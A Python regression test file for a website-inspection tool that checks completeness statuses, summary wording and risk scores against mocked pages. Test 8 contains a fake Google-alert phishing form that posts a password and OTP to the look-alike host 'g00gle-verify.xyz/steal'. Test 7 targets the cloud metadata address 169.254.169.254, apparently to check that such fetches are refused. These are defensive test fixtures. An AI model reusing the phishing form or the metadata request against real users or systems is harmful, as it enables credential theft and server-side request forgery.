"""
Regression Tests for Inspection Completeness & Reporting Audit.
Covers all 10 required scenarios plus backwards compatibility and scoring parity.
"""

import os
import sys
import httpx

ROOT_DIR = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
if ROOT_DIR not in sys.path:
    sys.path.insert(0, ROOT_DIR)

from website_intelligence.dynamic_inspector import DynamicInspectionResult
from website_intelligence.evidence_engine import inspect_html_snapshot, inspect_website_static
from website_intelligence.fetcher import SafeWebsiteFetcher
from website_intelligence.models import CompletenessInfo, InspectionCompletenessStatus

STATIC_SAFE_HTML = """
<html><head><title>IRCTC Next Generation eTicketing</title></head><body>
  <h1>Welcome to Indian Railways</h1>
  <p>Book train tickets, check PNR status, and view train schedules online.</p>
</body></html>
"""


def public_dns(host: str, port: int):
    return ["93.184.216.34"]


def _mock_fetcher(html: str, status: int = 200) -> SafeWebsiteFetcher:
    return SafeWebsiteFetcher(
        dns_resolver=public_dns,
        transport=httpx.MockTransport(
            lambda req: httpx.Response(status, headers={"Content-Type": "text/html"}, text=html)
        ),
    )


def test_1_static_complete_dynamic_unavailable():
    fetcher = _mock_fetcher(STATIC_SAFE_HTML)
    rep = inspect_website_static(
        "https://www.irctc.co.in/",
        fetcher=fetcher,
        include_dynamic=True,
        dynamic_runner=lambda u: DynamicInspectionResult(
            attempted=False,
            dynamic_content_inspected=False,
            status_reason="Playwright browser runtime is not installed; fell back to static HTML inspection.",
        ),
        threat_intel_lookup=lambda d: None,
    )
    assert rep.inspection.static_html_status == "COMPLETE"
    assert rep.inspection.overall_inspection_status == "PARTIAL"
    assert rep.inspection.dimension_statuses["static_html_analysis"] == "COMPLETED"
    assert rep.inspection.dimension_statuses["dynamic_javascript"] == "UNAVAILABLE"
    assert rep.inspection.dimension_statuses["threat_intelligence"] == "COMPLETED"
    assert rep.inspection.dimension_statuses["redirect_handling"] == "COMPLETED"
    assert rep.inspection.dynamic_content_inspected is False
    assert ".;" not in rep.plain_language_summary.what_could_not_be_verified


def test_2_static_complete_threat_intel_unavailable():
    def broken_ti(domain: str):
        raise RuntimeError("Threat intel DB timeout")

    fetcher = _mock_fetcher(STATIC_SAFE_HTML)
    rep = inspect_website_static(
        "https://www.irctc.co.in/",
        fetcher=fetcher,
        threat_intel_lookup=broken_ti,
    )
    assert rep.inspection.static_html_status == "COMPLETE"
    assert rep.inspection.overall_inspection_status == "PARTIAL"
    assert rep.threat_intelligence["status"] == "unavailable"
    assert rep.inspection.dimension_statuses["threat_intelligence"] == "UNAVAILABLE"


def test_3_redirect_handling_not_inspected():
    rep = inspect_html_snapshot(
        submitted_url="https://www.irctc.co.in/",
        final_url="https://www.irctc.co.in/",
        html=STATIC_SAFE_HTML,
        redirects=None,
        threat_intel_lookup=lambda d: None,
    )
    assert rep.inspection.dimension_statuses["redirect_handling"] == "NOT_INSPECTED"
    assert rep.inspection.overall_inspection_status == "PARTIAL"


def test_4_no_forms_in_static_html_uses_scope_qualified_wording():
    rep = inspect_html_snapshot(
        submitted_url="https://www.irctc.co.in/",
        final_url="https://www.irctc.co.in/",
        html=STATIC_SAFE_HTML,
        redirects=[],
    )
    assert len(rep.forms) == 0
    assert "inspected static HTML" in rep.plain_language_summary.what_website_asks
    assert "JavaScript-rendered" in rep.plain_language_summary.what_website_asks
    assert "inspected static HTML" in rep.plain_language_summary.where_info_sent


def test_5_js_rendered_form_absent_from_static_dom():
    spa_shell = "<html><body><div id='root'></div><script src='/app.js'></script></body></html>"
    hydrated = """
    <html><head><title>Login</title></head><body><div id="root">
      <form action="/auth" method="post">
        <input type="email" name="email" />
        <input type="password" name="password" />
      </form>
    </div></body></html>
    """
    fetcher = _mock_fetcher(spa_shell)

    r_static = inspect_website_static("https://spa.example.com/", fetcher=fetcher, include_dynamic=False)
    assert len(r_static.forms) == 0
    assert r_static.inspection.static_html_status == "PARTIAL"
    assert r_static.inspection.overall_inspection_status == "PARTIAL"

    r_dyn = inspect_website_static(
        "https://spa.example.com/",
        fetcher=fetcher,
        include_dynamic=True,
        dynamic_runner=lambda u: DynamicInspectionResult(
            attempted=True,
            dynamic_content_inspected=True,
            rendered_html=hydrated,
            final_url=u,
            status_reason="Dynamic DOM rendered.",
        ),
        threat_intel_lookup=lambda d: None,
    )
    assert len(r_dyn.forms) == 1
    assert r_dyn.inspection.static_html_status == "COMPLETE"
    assert r_dyn.inspection.overall_inspection_status == "COMPLETE"


def test_6_all_applicable_dimensions_completed():
    fetcher = _mock_fetcher(STATIC_SAFE_HTML)
    rep = inspect_website_static(
        "https://www.irctc.co.in/",
        fetcher=fetcher,
        include_dynamic=True,
        dynamic_runner=lambda u: DynamicInspectionResult(
            attempted=True,
            dynamic_content_inspected=True,
            rendered_html=STATIC_SAFE_HTML,
            final_url=u,
            status_reason="Dynamic DOM rendered.",
        ),
        threat_intel_lookup=lambda d: None,
    )
    assert rep.inspection.static_html_status == "COMPLETE"
    assert rep.inspection.overall_inspection_status == "COMPLETE"
    assert all(v == "COMPLETED" for v in rep.inspection.dimension_statuses.values())


def test_7_failed_website_fetch_is_failed():
    rep = inspect_website_static("http://169.254.169.254/latest/meta-data/")
    assert rep.inspection.static_html_status == "FAILED"
    assert rep.inspection.overall_inspection_status == "FAILED"
    assert rep.risk.verdict == "UNABLE TO INSPECT"
    assert rep.risk.score is None


def test_8_genuine_high_risk_form_destination_scoring_unchanged():
    phish_html = """
    <html><head><title>Google Account Alert</title></head><body>
      <h1>Verify Immediately</h1>
      <form action="https://g00gle-verify.xyz/steal" method="post">
        <input type="password" name="password" />
        <input type="text" name="otp" placeholder="Enter 6-digit SMS OTP" />
      </form>
    </body></html>
    """
    rep = inspect_html_snapshot(
        submitted_url="https://login-check.example.com/",
        final_url="https://login-check.example.com/",
        html=phish_html,
        redirects=[],
        threat_intel_lookup=lambda d: None,
    )
    assert rep.risk.verdict == "CRITICAL RISK"
    assert rep.risk.score == 100


def test_9_and_10_legitimate_site_zero_findings_incomplete_coverage():
    fetcher = _mock_fetcher(STATIC_SAFE_HTML)
    rep = inspect_website_static(
        "https://www.irctc.co.in/",
        fetcher=fetcher,
        include_dynamic=False,
        threat_intel_lookup=None,
    )
    assert rep.inspection.static_html_status == "COMPLETE"
    assert rep.inspection.overall_inspection_status == "PARTIAL"
    assert rep.inspection.dimension_statuses["threat_intelligence"] == "NOT_INSPECTED"
    assert ".;" not in rep.plain_language_summary.what_could_not_be_verified
    assert rep.risk.score == 0
    assert rep.risk.verdict == "SAFE SIGNALS DETECTED"
    assert "0/100 means no risk indicators were scored within the inspected scope" in rep.plain_language_summary.why_suspicious_or_not
    assert "does not certify the website as legitimate or harmless" in rep.plain_language_summary.why_suspicious_or_not


def test_backwards_compatibility_older_completeness_payload():
    old_comp = CompletenessInfo(
        response_fetch_complete=True,
        static_html_analysis_complete=True,
        inspection_completeness=InspectionCompletenessStatus.COMPLETE_STATIC,
        completeness_reason="Legacy payload",
    )
    assert old_comp.static_html_status == "FAILED"  # default before engine recomputes
    rep = inspect_html_snapshot(
        submitted_url="https://example.org/",
        final_url="https://example.org/",
        html=STATIC_SAFE_HTML,
        completeness=old_comp,
        redirects=[],
        threat_intel_lookup=lambda d: None,
    )
    assert rep.inspection.static_html_status == "COMPLETE"
    assert rep.inspection.overall_inspection_status == "COMPLETE"
